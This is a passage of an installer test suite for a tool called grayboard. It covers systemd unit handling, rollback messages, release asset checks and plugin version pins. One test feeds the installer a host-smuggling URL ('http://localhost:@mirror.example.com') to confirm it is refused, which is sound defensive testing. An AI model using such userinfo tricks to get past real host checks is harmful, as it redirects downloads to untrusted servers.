  expect(r.out).toContain(`WARNING: the unit runs /usr/local/bin/grayboard-server, but this install put the server at ${join(dir, "bin", "grayboard-server")}`);
  publish(undefined, { deploy: { ...DEPLOY, "deploy-grayboard.service": `[Service]\nExecStart=${join(dir, "bin", "grayboard-server")} --flag\n` } });
  rmSync(UNIT());
  const ok = install({ unit: false });
  expect(ok.code, ok.err).toBe(0);
  expect(ok.out).not.toContain("WARNING");
});

test("a failed restart after replacing the unit prints a rollback that restores the unit and reloads too", () => {
  mkdirSync(UNIT_DIR(), { recursive: true });
  writeFileSync(UNIT(), "old unit");
  const r = install({ health: "stale", env: { GRAYBOARD_DEPLOY_REPLACE: "1" } });
  expect(r.code).toBe(1);
  expect(r.err).toContain(`Roll back: cp -p ${UNIT()}.prev ${UNIT()} && systemctl daemon-reload && cp -p ${join(dir, "bin", "grayboard-server.prev")}`);
});

// A host without systemctl can't be a systemd server: the binaries install, the deploy files don't.
test("a host with no systemctl installs the binaries, fetches no deploy files, and says why", () => {
  const bare = join(dir, "bare");
  mkdirSync(bare);
  for (const d of [join(dir, "stubs"), ...(process.env.PATH ?? "").split(":")]) {
    if (!d || !existsSync(d)) continue;
    for (const f of readdirSync(d)) {
      if (f === "systemctl" || existsSync(join(bare, f))) continue;
      try { symlinkSync(join(d, f), join(bare, f)); } catch {}
    }
  }
  const r = install({ path: bare });
  expect(r.code, r.err).toBe(0);
  expect(r.out).toContain("this host has no systemctl");
  expect(readFileSync(join(dir, "downloads.log"), "utf8")).not.toContain("deploy-");
  for (const f of [UNIT(), CADDYFILE(), BACKUP()]) expect(existsSync(f), f).toBe(false);
  expect(readFileSync(join(dir, "bin", "grayboard-server"), "utf8")).toBe(STUB_BIN);
});

// The release publishes what install.sh asks for by name (#395 item 6): a typo here
// fails every server install after the release, and releases are immutable.
test("every deploy asset install.sh takes is one release.yml publishes and signs", () => {
  const sh = readFileSync(join(ROOT, "install.sh"), "utf8");
  const yml = readFileSync(join(ROOT, ".github", "workflows", "release.yml"), "utf8");
  const names = sh.match(/^deploy_assets=\(([^)]*)\)/m)?.[1]?.trim().split(/\s+/) ?? [];
  expect(names.length).toBe(3);
  for (const name of names) {
    expect(yml, name).toContain(name);
    expect(yml, `${name} is copied into the release dir`).toMatch(new RegExp(`cp [^\\n]*${name.replace(/[.-]/g, "\\$&")}`));
  }
  expect(yml).toMatch(/sha256sum[^\n]*deploy-\*/);
});

test("GRAYBOARD_NO_DEPLOY=1, and a CLI-only install, fetch and place no deploy files", () => {
  publish(undefined, { deploy: {} });
  const r = install({ env: { GRAYBOARD_NO_DEPLOY: "1" } });
  expect(r.code, r.err).toBe(0);
  for (const f of [UNIT(), CADDYFILE(), BACKUP()]) expect(existsSync(f), f).toBe(false);
  publish();
  rmSync(join(dir, "downloads.log"), { force: true });
  const cli = install({ server: false });
  expect(cli.code, cli.err).toBe(0);
  expect(readFileSync(join(dir, "downloads.log"), "utf8")).not.toContain("deploy-");
  for (const f of [UNIT(), CADDYFILE(), BACKUP()]) expect(existsSync(f), f).toBe(false);
});

test("GRAYBOARD_RELEASES_URL: http only to this machine, trailing slashes dropped, empty means GitHub", () => {
  const refused = install({ releasesUrl: "http://mirror.example.com" });
  expect(refused.code).toBe(1);
  expect(refused.err).toContain("GRAYBOARD_RELEASES_URL must be https (or http to localhost): http://mirror.example.com");
  expect(existsSync(join(dir, "healthz.log"))).toBe(false);
  // curl would read "localhost:" as user info and connect to mirror.example.com.
  const userinfo = install({ releasesUrl: "http://localhost:@mirror.example.com" });
  expect(userinfo.code).toBe(1);
  expect(userinfo.err).toContain("must not carry user info");

  const local = install({ releasesUrl: "http://127.0.0.1:8080//" });
  expect(local.code).toBe(0);
  expect(local.out).toMatch(/downloading http:\/\/127\.0\.0\.1:8080\/[^/]+\/[^/]+\/releases\/download\/v9\.9\.9\//);

  const empty = install({ releasesUrl: "" });
  expect(empty.code).toBe(0);
  expect(empty.out).toContain("downloading https://github.com/");
});

test("an install removes staging dirs an interrupted install left, keeping a recent one (#317)", () => {
  const bin = join(dir, "bin");
  const stale = join(bin, ".grayboard-install.AAAAAA"), fresh = join(bin, ".grayboard-install.BBBBBB");
  for (const d of [stale, fresh]) { mkdirSync(d); writeFileSync(join(d, "grayboard"), "partial"); }
  const old = (Date.now() - 2 * 60 * 60 * 1000) / 1000;
  utimesSync(stale, old, old);
  const r = install();
  expect(r.code, r.err).toBe(0);
  expect(r.out).toContain(`grayboard: removed ${stale}, left by an interrupted install`);
  expect(existsSync(stale)).toBe(false);
  expect(existsSync(join(fresh, "grayboard"))).toBe(true);
});

test("a server whose client release floor is past the Claude Code plugin pin is refused, naming the pin-first order (#1735)", () => {
  // The stub server reports 9.9.9 as its floor.
  pinPlugin("v9.9.8");
  expectRefused(install(), "v9.9.9's server refuses clients below 9.9.9, but the Claude Code plugin is pinned to v9.9.8, so `grayboard update` can't bring plugins up to it. Merge v9.9.9's plugin-pin PR first");
  pinPlugin("v9.9.9-rc1");
  expectRefused(install(), "pinned to v9.9.9-rc1");
  expect(readFileSync(join(dir, "pin.log"), "utf8")).toContain("https://api.github.com/repos/nolnoch/grayboard/contents/.claude-plugin/marketplace.json");
});

test("a plugin pin at or past the server's floor installs; a CLI-only install doesn't read the pin (#1735)", () => {
  pinPlugin("v10.0.0");
  expect(install().code).toBe(0);
  rmSync(join(dir, "pin.log"));
  pinPlugin("v1.0.0");
  const r = install({ server: false });
  expect(r.code, r.out + r.err).toBe(0);
  expect(existsSync(join(dir, "pin.log"))).toBe(false);
});

test("an unreadable plugin pin, or a server reporting no floor, is refused (#1735)", () => {
  pinPlugin(null);
  expectRefused(install(), "couldn't read the Claude Code plugin pin from https://api.github.com/repos/nolnoch/grayboard/contents/.claude-plugin/marketplace.json");
  writeFileSync(join(dir, "marketplace.json"), "{}");
  expectRefused(install(), "the Claude Code plugin pin at https://api.github.com/repos/nolnoch/grayboard/contents/.claude-plugin/marketplace.json names no release");
  pinPlugin("v9.9.9");
  const quiet = "#!/bin/sh\n[ \"$1\" = --version ] && echo 9.9.9\n";
  publish({ ...RELEASE, "grayboard-server": quiet });
  expectRefused(install(), "the downloaded grayboard-server reports no client release floor ('')");
});
